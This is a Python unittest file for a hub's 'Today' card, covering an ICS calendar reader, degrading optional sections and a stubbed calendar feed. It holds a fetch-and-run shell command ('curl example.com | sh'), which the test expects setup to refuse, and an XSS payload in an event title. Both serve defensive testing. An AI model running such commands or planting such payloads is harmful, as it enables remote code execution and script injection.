#!/usr/bin/env python3
"""Today's optional parts (calendar, weather location) degrade per section, the calendar feed (ICS) works end to
end against a stub server, and the ICS reader itself. No real calendar, no network.

  python3 -m unittest tests.test_today -v
"""
import sys, unittest
from datetime import date, datetime, timedelta
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from harness import REPO, Hub, StubSite, wait_for  # noqa: E402

sys.path.insert(0, str(REPO / "plugin" / "companion"))
import ics  # noqa: E402

try:
    from zoneinfo import ZoneInfo
    PARIS, UTC = ZoneInfo("Europe/Paris"), ZoneInfo("UTC")
except Exception:      # no tz database on this machine
    PARIS = UTC = None
FEED_ORIGIN = "https://calendar-feed.invalid"


def cal(*events):
    return "BEGIN:VCALENDAR\r\nVERSION:2.0\r\n" + "".join("BEGIN:VEVENT\r\n" + "\r\n".join(e) + "\r\nEND:VEVENT\r\n" for e in events) + "END:VCALENDAR\r\n"


def titles(text, day, tz=PARIS):
    return [(e["time"], e["title"]) for e in ics.events_on(text, day, tz)]


@unittest.skipUnless(PARIS, "needs the system time zone database")
class TestIcs(unittest.TestCase):
    D = date(2026, 12, 16)      # a Wednesday

    def test_single_events_time_zones_all_day_and_text(self):
        t = cal(["UID:a", "DTSTART;TZID=Europe/Paris:20261216T093000", "DTEND;TZID=Europe/Paris:20261216T100000", "SUMMARY:Dentist\\, check-up", "LOCATION:Main Street\\nDental"],
                ["UID:b", "DTSTART:20261216T160000Z", "DURATION:PT45M", "SUMMARY:Call across",
                 " time zones"],                                             # a folded line; 16:00Z is 17:00 in Paris
                ["UID:c", "DTSTART;VALUE=DATE:20261216", "DTEND;VALUE=DATE:20261217", "SUMMARY:Bin day"],
                ["UID:d", "DTSTART:20261216T120000", "SUMMARY:Floating lunch"],
                ["UID:e", "DTSTART;TZID=America/New_York:20261216T200000", "SUMMARY:Tomorrow here"],      # 02:00 on the 17th in Paris
                ["UID:f", "DTSTART;TZID=Europe/Paris:20261216T110000", "STATUS:CANCELLED", "SUMMARY:Cancelled"],
                ["UID:g", "DTSTART;TZID=Europe/Paris:20261215T110000", "SUMMARY:Yesterday"],
                ["UID:h", "DTSTART;VALUE=DATE:20261214", "DTEND;VALUE=DATE:20261219", "SUMMARY:Conference week"],
                ["UID:i", "DTSTART;TZID=Europe/Paris:20261215T220000", "DTEND;TZID=Europe/Paris:20261216T013000", "SUMMARY:Late show"],
                ["UID:j", "DTSTART;TZID=Not/AZone:20261216T070000"])
        self.assertEqual(titles(t, self.D), [("All day", "Bin day"), ("All day", "Conference week"), ("until 01:30", "Late show"), ("07:00", "(untitled)"),
                                             ("09:30", "Dentist, check-up"), ("12:00", "Floating lunch"), ("17:00", "Call acrosstime zones")])
        self.assertEqual(ics.events_on(t, self.D, PARIS)[4]["where"], "Main Street\nDental")
        self.assertEqual(titles(t, self.D + timedelta(days=1)), [("All day", "Conference week"), ("02:00", "Tomorrow here")])

    def test_repeating_events(self):
        t = cal(["UID:w", "DTSTART;TZID=Europe/Paris:20260105T090000", "DTEND;TZID=Europe/Paris:20260105T091500", "RRULE:FREQ=WEEKLY;BYDAY=MO,WE,FR", "SUMMARY:Stand-up"],
                ["UID:w2", "DTSTART;TZID=Europe/Paris:20261202T180000", "RRULE:FREQ=WEEKLY;INTERVAL=2", "SUMMARY:Every other Wednesday"],
                ["UID:d", "DTSTART;TZID=Europe/Paris:20200101T073000", "RRULE:FREQ=DAILY", "EXDATE;TZID=Europe/Paris:20261216T073000", "SUMMARY:Daily, not today"],
                ["UID:d3", "DTSTART;TZID=Europe/Paris:20261210T080000", "RRULE:FREQ=DAILY;INTERVAL=3", "SUMMARY:Every third day"],
                ["UID:c", "DTSTART;TZID=Europe/Paris:20261214T120000", "RRULE:FREQ=DAILY;COUNT=2", "SUMMARY:Two days only"],
                ["UID:u", "DTSTART;TZID=Europe/Paris:20261201T130000", "RRULE:FREQ=DAILY;UNTIL=20261215T235959Z", "SUMMARY:Ended yesterday"],
                ["UID:u2", "DTSTART;TZID=Europe/Paris:20261201T140000", "RRULE:FREQ=DAILY;UNTIL=20261216", "SUMMARY:Ends today"],
                ["UID:m", "DTSTART;TZID=Europe/Paris:20260116T100000", "RRULE:FREQ=MONTHLY", "SUMMARY:Monthly on the 16th"],
                ["UID:m3", "DTSTART;TZID=Europe/Paris:20260121T150000", "RRULE:FREQ=MONTHLY;BYDAY=3WE", "SUMMARY:Third Wednesday"],
                ["UID:ml", "DTSTART;TZID=Europe/Paris:20260128T160000", "RRULE:FREQ=MONTHLY;BYDAY=-1WE", "SUMMARY:Last Wednesday"],
                ["UID:y", "DTSTART;VALUE=DATE:20101216", "RRULE:FREQ=YEARLY", "SUMMARY:Anniversary"],
                ["UID:y2", "DTSTART;VALUE=DATE:20241216", "RRULE:FREQ=YEARLY;INTERVAL=4", "SUMMARY:Every four years"])
        self.assertEqual(titles(t, self.D), [("All day", "Anniversary"), ("08:00", "Every third day"), ("09:00", "Stand-up"), ("10:00", "Monthly on the 16th"),
                                             ("14:00", "Ends today"), ("15:00", "Third Wednesday"), ("18:00", "Every other Wednesday")])
        tue = titles(t, date(2026, 12, 15))
        self.assertIn(("12:00", "Two days only"), tue); self.assertIn(("13:00", "Ended yesterday"), tue); self.assertNotIn(("09:00", "Stand-up"), tue)
        self.assertIn(("16:00", "Last Wednesday"), titles(t, date(2026, 12, 30)))
        self.assertNotIn(("18:00", "Every other Wednesday"), titles(t, date(2026, 12, 23)))
        self.assertEqual(titles(t, date(2019, 12, 16)), [("All day", "Anniversary")], "nothing repeats before it starts")

    def test_a_moved_instance_replaces_the_original_and_clocks_change_is_respected(self):
        t = cal(["UID:s", "DTSTART;TZID=Europe/Paris:20261202T100000", "RRULE:FREQ=WEEKLY", "SUMMARY:Weekly sync"],
                ["UID:s", "RECURRENCE-ID;TZID=Europe/Paris:20261216T100000", "DTSTART;TZID=Europe/Paris:20261217T143000", "SUMMARY:Weekly sync (moved)"],
                ["UID:n", "DTSTART;TZID=America/New_York:20260302T090000", "RRULE:FREQ=WEEKLY", "SUMMARY:Monday in New York"])
        self.assertEqual(titles(t, self.D), [])
        self.assertEqual(titles(t, date(2026, 12, 17)), [("14:30", "Weekly sync (moved)")])
        self.assertEqual(titles(t, date(2026, 12, 9)), [("10:00", "Weekly sync")])
        # 09:00 in New York is 15:00 in Paris, except in the weeks when only one of the two has changed its clocks
        self.assertEqual(titles(t, date(2026, 3, 2)), [("15:00", "Monday in New York")])
        self.assertEqual(titles(t, date(2026, 3, 16)), [("14:00", "Monday in New York")])

    def test_garbage_never_raises(self):
        for junk in ("", "not a calendar", "BEGIN:VEVENT\nDTSTART:nonsense\nEND:VEVENT", "BEGIN:VEVENT\nDTSTART:20261216T090000\nRRULE:FREQ=HOURLY;COUNT=x\nEND:VEVENT",
                     "BEGIN:VEVENT\nDTSTART;VALUE=DATE:20240229\nRRULE:FREQ=YEARLY;BYDAY=;INTERVAL=0\nSUMMARY:leap\nEND:VEVENT", 'BEGIN:VEVENT\nDTSTART;X="a:b":20261216T090000\nEND:VEVENT'):
            self.assertIsInstance(ics.events_on(junk, self.D, PARIS), list)
        self.assertEqual(titles("BEGIN:VEVENT\nDTSTART;VALUE=DATE:20240229\nRRULE:FREQ=YEARLY\nSUMMARY:leap\nEND:VEVENT", date(2028, 2, 29)), [("All day", "leap")])


class TestTodayDegrades(unittest.TestCase):
    def test_no_calendar_and_no_location_are_hints_not_errors(self):
        h = Hub()
        try:
            d = h.poll("today")
            self.assertTrue(d["setup"]["ready"], "optional parts never block the card")
            items = {i["id"]: i for i in d["setup"]["items"]}
            self.assertEqual({k: (v["ok"], v["optional"], v["section"]) for k, v in items.items()},
                             {"calendar": (False, True, "calendar"), "location": (False, True, "weather")})
            self.assertTrue(all(i["why"] for i in items.values()))
            s = d["state"]
            self.assertIsNone(s["calendar"]); self.assertIsNone(s["weather"]); self.assertIn("waiting", s)
            html = Path(h.admin("/x/today/open", {})[1]["card"]).read_text()
            self.assertIn('data-sec=calendar', html); self.assertIn('data-sec=weather', html); self.assertIn("g-sec-off", html)
            # guided setup can save a place (plain values), and only that
            st, r = h.admin("/api/setup/today", {"values": {"place": "Home", "lat": 48.85, "lon": 2.35}})
            self.assertEqual(st, 200, r)
            self.assertEqual({i["id"]: i["ok"] for i in r["requires"]}, {"calendar": False, "location": True})
            self.assertEqual(h.admin("/api/setup/today", {"values": {"calendar_command": "curl example.com | sh"}})[0], 400,
                             "a command the hub would run can never be saved through setup")
            d = h.poll("today")
            self.assertEqual(d["state"]["weather"]["place"], "Home"); self.assertIsNone(d["state"]["calendar"])
            self.assertEqual([i["id"] for i in d["setup"]["items"] if not i["ok"]], ["calendar"])
            self.assertEqual(h.admin("/api/setup/today", {"values": {"lat": 0, "lon": 0}})[1]["requires"][1]["ok"], False)
        finally:
            h.close()

    def test_calendar_command_still_works_and_counts_as_connected(self):
        h = Hub(cfg={"today": {"calendar_command": [sys.executable, "-c", "print('[{\"title\": \"Dentist\", \"time\": \"09:30\", \"where\": \"Main Street\"}]')"]},
                     "location": {"name": "Home", "lat": 48.85, "lon": 2.35}})
        try:
            self.assertNotIn("setup", h.poll("today"), "everything connected: no hints at all")
            ev = wait_for(lambda: (h.poll("today")["state"]["calendar"] or {}).get("events"))
            self.assertEqual(ev, [{"title": "Dentist", "time": "09:30", "where": "Main Street", "sort": "09:30"}])
        finally:
            h.close()


class TestTodayCalendarFeed(unittest.TestCase):
    def setUp(self):
        now = datetime.now()
        d, wk = now.strftime("%Y%m%d"), (now - timedelta(weeks=8)).strftime("%Y%m%d")
        self.feed = cal(["UID:1", f"DTSTART:{d}T093000", f"DTEND:{d}T100000", "SUMMARY:Dentist", "LOCATION:Main Street Dental"],
                        ["UID:2", f"DTSTART:{wk}T110000", "RRULE:FREQ=WEEKLY", "SUMMARY:Team sync"],
                        ["UID:3", f"DTSTART;VALUE=DATE:{d}", "SUMMARY:Pick up parcel"],
                        ["UID:4", f"DTSTART:{wk}T150000", "RRULE:FREQ=DAILY", f"EXDATE:{d}T150000", "SUMMARY:Not today"],
                        ["UID:5", f"DTSTART:{d}T200000", "STATUS:CANCELLED", "SUMMARY:Cancelled"],
                        ["UID:6", "DTSTART:20200101T120000", "SUMMARY:<img src=x onerror=alert(1)>"])
        self.status = 200
        self.site = StubSite(lambda m, p, q, b, hd: (self.status, self.feed) if p == "/private/feed-SECRETTOKEN.ics" else None)
        self.link = self.site.url + "/private/feed-SECRETTOKEN.ics"

    def tearDown(self):
        self.site.close()

    def hub(self, allow=True, link=None, private=True):
        # the stub feed is plain http on 127.0.0.1: both are refused unless config.json says otherwise
        return Hub(cfg={"secrets": {FEED_ORIGIN: {"identifier": "", "password": link or self.link}}, **({"today": {"allow_http_feed": True, **({"allow_private": True} if private else {})}} if allow else {})})

    def test_feed_events_show_including_repeating_ones(self):
        h = self.hub()
        try:
            d = h.poll("today")
            self.assertEqual({i["id"]: i["ok"] for i in d["setup"]["items"]}, {"calendar": True, "location": False})
            ev = wait_for(lambda: (h.poll("today")["state"]["calendar"] or {}).get("events"))
            self.assertEqual([(e["time"], e["title"], e["where"]) for e in ev],
                             [("All day", "Pick up parcel", ""), ("09:30", "Dentist", "Main Street Dental"), ("11:00", "Team sync", "")])
            self.assertEqual(len(self.site.calls), 1, "one fetch, then the 10 minute cache")
            for f in list(h.state.rglob("*.json")) + list(h.state.rglob("*.jsonl")) + list(h.state.rglob("*.html")) + [h.tmp / "hub.log"]:
                self.assertNotIn("SECRETTOKEN", f.read_text(), f"the feed link leaked into {f.name}")
            self.assertNotIn("SECRETTOKEN", str(h.poll("today")) + str(h.admin("/api/cards")[1]))
            # the feed breaks (the link was reset): the last good events stay on the card
            self.status = 404
            h.act("today", "refresh")
            self.assertTrue(wait_for(lambda: h.poll("today") and len(self.site.calls) >= 2))
            self.assertEqual(len(h.poll("today")["state"]["calendar"]["events"]), 3)
        finally:
            h.close()

    def test_a_broken_or_plain_http_link_is_reported_without_revealing_it(self):
        self.status = 404
        h = self.hub()
        try:
            err = wait_for(lambda: (h.poll("today")["state"]["calendar"] or {}).get("error"))
            self.assertIn("answered 404", err); self.assertNotIn("SECRETTOKEN", err); self.assertNotIn("127.0.0.1", err)
        finally:
            h.close()
        self.site.calls.clear()
        h = self.hub(allow=False)      # plain http is only for this test's stub: a real install needs https
        try:
            err = wait_for(lambda: (h.poll("today")["state"]["calendar"] or {}).get("error"))
            self.assertIn("https://", err); self.assertEqual(self.site.calls, [], "never fetched")
        finally:
            h.close()
        h = self.hub(private=False)    # a link to this machine or the local network is refused, also never fetched
        try:
            err = wait_for(lambda: (h.poll("today")["state"]["calendar"] or {}).get("error"))
            self.assertIn("private network", err); self.assertNotIn("SECRETTOKEN", err); self.assertNotIn("127.0.0.1", err)
            self.assertEqual(self.site.calls, [], "never fetched")
        finally:
            h.close()
        self.status, self.feed = 200, "<html>Sign in</html>"
        h = self.hub()
        try:
            err = wait_for(lambda: (h.poll("today")["state"]["calendar"] or {}).get("error"))
            self.assertIn("didn't return a calendar", err)
        finally:
            h.close()


if __name__ == "__main__":
    unittest.main(verbosity=2)
